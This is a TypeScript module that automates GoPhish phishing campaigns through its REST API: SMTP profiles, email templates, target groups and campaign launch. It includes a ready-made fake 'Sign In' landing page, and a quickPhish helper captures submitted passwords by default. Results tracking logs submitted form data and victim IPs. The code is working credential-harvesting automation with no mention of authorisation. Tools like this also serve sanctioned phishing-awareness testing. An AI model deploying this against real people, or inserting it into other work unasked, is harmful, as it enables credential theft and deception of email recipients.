/**
 * GoPhish Phishing Campaign Manager
 *
 * Automates GoPhish deployment, campaign creation, landing page templates,
 * sending profiles, and result extraction via its REST API.
 *
 * All functions are async, error-safe, and return structured results.
 */

import { randomUUID } from "node:crypto";

// ── Types ────────────────────────────────────────────────────────

export interface PhishingApiConfig {
  host: string;                // e.g. "http://localhost:3333"
  apiKey: string;              // GoPhish API key from admin UI
  timeoutMs?: number;
}

export interface SendProfile {
  name: string;
  fromAddress: string;
  host: string;
  username?: string;
  password?: string;
  protocol: "SMTP" | "SMTPS";
}

export interface LandingPage {
  name: string;
  html: string;
  captureSubmit: boolean;
  capturePasswords?: boolean;
  redirectUrl?: string;  // URL to redirect after capture
}

export interface PhishingTemplate {
  name: string;
  subject: string;
  text?: string;
  html?: string;
  envelopeFrom?: string;
}

export interface GroupTarget {
  email: string;
  firstName?: string;
  lastName?: string;
  position?: string;
}

export interface Campaign {
  name: string;
  template: PhishingTemplate;
  landingPage: LandingPage;
  sendProfile: SendProfile;
  targets: GroupTarget[];
  url?: string;       // The phishing URL to send
  launchDate?: string; // ISO timestamp; empty = launch now
}

export interface CampaignResult {
  id: number;
  name: string;
  status: string;
  totalSent: number;
  totalOpened: number;
  totalClicked: number;
  totalSubmitted: number;
  totalReported?: number;
  startDate?: string;
  endDate?: string;
  results: Array<{
    email: string;
    status: string;
    opened: boolean;
    openedAt?: string;
    clicked: boolean;
    clickedAt?: string;
    submitted: boolean;
    submittedData?: Record<string, string>;
    ip?: string;
  }>;
}

export interface PhishingOpResult {
  ok: boolean;
  campaign?: CampaignResult;
  campaigns?: CampaignResult[];
  error?: string;
  durationMs: number;
  summary: string;
}

export interface DashboardStats {
  activeCampaigns: number;
  totalSent: number;
  totalOpened: number;
  totalClicked: number;
  totalSubmitted: number;
  uniqueTargets: number;
}

// ── API Client ────────────────────────────────────────────────────

class GophishApiClient {
  private readonly baseUrl: string;
  private readonly apiKey: string;
  private readonly timeoutMs: number;

  constructor(config: PhishingApiConfig) {
    this.baseUrl = config.host.replace(/\/+$/, "") + "/api";
    this.apiKey = config.apiKey;
    this.timeoutMs = config.timeoutMs ?? 10_000;
  }

  private async request<T>(
    method: string,
    path: string,
    body?: unknown,
  ): Promise<{ ok: boolean; data?: T; error?: string }> {
    try {
      const res = await fetch(`${this.baseUrl}${path}`, {
        method,
        headers: {
          "Content-Type": "application/json",
          Authorization: this.apiKey,
        },
        body: body ? JSON.stringify(body) : undefined,
        signal: AbortSignal.timeout(this.timeoutMs),
      });

      if (!res.ok) {
        const text = await res.text();
        return { ok: false, error: `GoPhish API ${res.status}: ${text.slice(0, 300)}` };
      }

      // 201 Created returns empty body sometimes
      const text = await res.text();
      if (!text) return { ok: true };
      return { ok: true, data: JSON.parse(text) as T };
    } catch (err) {
      return { ok: false, error: `GoPhish connection error: ${err instanceof Error ? err.message : String(err)}` };
    }
  }

  async createSendProfile(profile: SendProfile): Promise<{ ok: boolean; id?: number; error?: string }> {
    const r = await this.request<{ id: number }>("POST", "/smtp/", profile);
    if (!r.ok) return { ok: false, error: r.error };
    return { ok: true, id: r.data!.id };
  }

  async createLandingPage(page: LandingPage): Promise<{ ok: boolean; id?: number; error?: string }> {
    const r = await this.request<{ id: number }>("POST", "/pages/", {
      name: page.name,
      html: page.html,
      capture_submitted_data: page.captureSubmit,
      capture_passwords: page.capturePasswords ?? false,
      redirect_url: page.redirectUrl,
    });
    if (!r.ok) return { ok: false, error: r.error };
    return { ok: true, id: r.data!.id };
  }

  async createTemplate(tpl: PhishingTemplate): Promise<{ ok: boolean; id?: number; error?: string }> {
    const r = await this.request<{ id: number }>("POST", "/templates/", {
      name: tpl.name,
      subject: tpl.subject,
      text: tpl.text,
      html: tpl.html,
      envelope_sender: tpl.envelopeFrom,
    });
    if (!r.ok) return { ok: false, error: r.error };
    return { ok: true, id: r.data!.id };
  }

  async createGroup(
    name: string,
    targets: GroupTarget[],
  ): Promise<{ ok: boolean; id?: number; error?: string }> {
    const r = await this.request<{ id: number }>("POST", "/groups/", {
      name,
      targets: targets.map((t) => ({
        email: t.email,
        first_name: t.firstName ?? "",
        last_name: t.lastName ?? "",
        position: t.position ?? "",
      })),
    });
    if (!r.ok) return { ok: false, error: r.error };
    return { ok: true, id: r.data!.id };
  }

  async launchCampaign(
    name: string,
    smtpId: number,
    templateId: number,
    pageId: number,
    groupId: number,
    url: string,
    launchDate?: string,
  ): Promise<{ ok: boolean; id?: number; error?: string }> {
    const body: Record<string, unknown> = {
      name,
      smtp_id: smtpId,
      template_id: templateId,
      page_id: pageId,
      groups: [groupId],
      url,
    };
    if (launchDate) body.launch_date = launchDate;

    const r = await this.request<{ id: number }>("POST", "/campaigns/", body);
    if (!r.ok) return { ok: false, error: r.error };
    return { ok: true, id: r.data!.id };
  }

  async getCampaign(id: number): Promise<CampaignResult | null> {
    const r = await this.request<CampaignResult>("GET", `/campaigns/${id}`);
    return r.data ?? null;
  }

  async listCampaigns(): Promise<CampaignResult[]> {
    const r = await this.request<CampaignResult[]>("GET", "/campaigns/");
    // Propagate a connection/API failure instead of returning [] — otherwise an
    // unreachable GoPhish is indistinguishable from a genuinely empty list and
    // the caller reports a false "0 campaigns" success.
    if (!r.ok) throw new Error(r.error ?? "Failed to list campaigns");
    return r.data ?? [];
  }

  async deleteCampaign(id: number): Promise<boolean> {
    const r = await this.request<unknown>("DELETE", `/campaigns/${id}`);
    return r.ok;
  }

  async getDashboardStats(): Promise<DashboardStats | null> {
    const campaigns = await this.listCampaigns();
    if (campaigns.length === 0) {
      return { activeCampaigns: 0, totalSent: 0, totalOpened: 0, totalClicked: 0, totalSubmitted: 0, uniqueTargets: 0 };
    }

    const active = campaigns.filter((c) => c.status === "Running" || c.status === "Queued");
    const totals = campaigns.reduce(
      (acc, c) => ({
        totalSent: acc.totalSent + c.totalSent,
        totalOpened: acc.totalOpened + c.totalOpened,
        totalClicked: acc.totalClicked + c.totalClicked,
        totalSubmitted: acc.totalSubmitted + c.totalSubmitted,
      }),
      { totalSent: 0, totalOpened: 0, totalClicked: 0, totalSubmitted: 0 },
    );

    return {
      activeCampaigns: active.length,
      ...totals,
      uniqueTargets: new Set(campaigns.flatMap((c) => c.results.map((r) => r.email))).size,
    };
  }
}

// ── Default Landing Page Templates ───────────────────────────────

export const LOGIN_LANDING_PAGE = `<!DOCTYPE html>
<html><head><title>Sign In Required</title>
<style>
body { font-family: -apple-system, sans-serif; display: flex; justify-content: center; align-items: center; min-height: 100vh; background: #f5f5f5; }
.card { background: white; padding: 2rem; border-radius: 8px; box-shadow: 0 2px 8px rgba(0,0,0,0.15); width: 360px; }
h2 { margin-bottom: 1.5rem; color: #333; }
input { width: 100%; padding: 10px; margin-bottom: 12px; border: 1px solid #ddd; border-radius: 4px; }
button { width: 100%; padding: 10px; background: #007bff; color: white; border: none; border-radius: 4px; cursor: pointer; }
</style></head><body>
<div class="card">
<h2>Sign In to Continue</h2>
<form method="POST" action="/capture">
<input type="email" name="email" placeholder="Email" required />
<input type="password" name="password" placeholder="Password" required />
<button type="submit">Sign In</button>
</form></div></body></html>`;

// ── High-Level Campaign Functions ────────────────────────────────

/**
 * Full phishing deployment: creates SMTP profile, landing page,
 * email template, target group, and launches the campaign.
 */
export async function deployPhishingCampaign(
  apiConfig: PhishingApiConfig,
  campaign: Campaign,
): Promise<PhishingOpResult> {
  const startedAt = Date.now();
  const client = new GophishApiClient(apiConfig);

  try {
    // 1. Create sending profile
    const smtp = await client.createSendProfile(campaign.sendProfile);
    if (!smtp.ok) return { ok: false, error: smtp.error, durationMs: Date.now() - startedAt, summary: "SMTP profile creation failed" };

    // 2. Create landing page
    const page = await client.createLandingPage(campaign.landingPage);
    if (!page.ok) return { ok: false, error: page.error, durationMs: Date.now() - startedAt, summary: "Landing page creation failed" };

    // 3. Create email template
    const tpl = await client.createTemplate(campaign.template);
    if (!tpl.ok) return { ok: false, error: tpl.error, durationMs: Date.now() - startedAt, summary: "Template creation failed" };

    // 4. Create target group
    const group = await client.createGroup(`${campaign.name} targets`, campaign.targets);
    if (!group.ok) return { ok: false, error: group.error, durationMs: Date.now() - startedAt, summary: "Group creation failed" };

    // 5. Launch campaign
    const launch = await client.launchCampaign(
      campaign.name,
      smtp.id!,
      tpl.id!,
      page.id!,
      group.id!,
      campaign.url ?? apiConfig.host.replace(":3333", ":8080"),
      campaign.launchDate,
    );
    if (!launch.ok) return { ok: false, error: launch.error, durationMs: Date.now() - startedAt, summary: "Campaign launch failed" };

    // 6. Fetch and return the created campaign
    const result = await client.getCampaign(launch.id!);
    return {
      ok: true,
      campaign: result ?? undefined,
      durationMs: Date.now() - startedAt,
      summary: `Campaign "${campaign.name}" deployed, targeting ${campaign.targets.length} recipients`,
    };
  } catch (err) {
    return {
      ok: false,
      error: `Phishing deploy error: ${err instanceof Error ? err.message : String(err)}`,
      durationMs: Date.now() - startedAt,
      summary: "Campaign deployment failed",
    };
  }
}

/**
 * List all GoPhish campaigns with stats.
 */
export async function listPhishingCampaigns(
  apiConfig: PhishingApiConfig,
): Promise<PhishingOpResult> {
  const startedAt = Date.now();
  const client = new GophishApiClient(apiConfig);

  try {
    const campaigns = await client.listCampaigns();
    const stats = await client.getDashboardStats();

    let summary = `${campaigns.length} campaign(s)`;
    if (stats) {
      summary += ` | ${stats.totalSent} sent, ${stats.totalOpened} opened, ${stats.totalClicked} clicked, ${stats.totalSubmitted} submitted`;
    }

    return {
      ok: true,
      campaigns,
      durationMs: Date.now() - startedAt,
      summary,
    };
  } catch (err) {
    return {
      ok: false,
      error: `List campaigns error: ${err instanceof Error ? err.message : String(err)}`,
      durationMs: Date.now() - startedAt,
      summary: "Failed to list campaigns",
    };
  }
}

/**
 * Quick deploy: create a campaign with defaults for a single target list.
 */
export async function quickPhish(
  apiConfig: PhishingApiConfig,
  campaignName: string,
  targets: GroupTarget[],
  subject: string,
  bodyHtml: string,
  fromAddress: string,
  smtpHost: string,
): Promise<PhishingOpResult> {
  return deployPhishingCampaign(apiConfig, {
    name: campaignName,
    template: {
      name: `${campaignName} template`,
      subject,
      html: bodyHtml,
    },
    landingPage: {
      name: `${campaignName} landing`,
      html: LOGIN_LANDING_PAGE,
      captureSubmit: true,
      capturePasswords: true,
      redirectUrl: "https://example.com",
    },
    sendProfile: {
      name: `${campaignName} SMTP`,
      fromAddress,
      host: smtpHost,
      protocol: "SMTP",
    },
    targets,
  });
}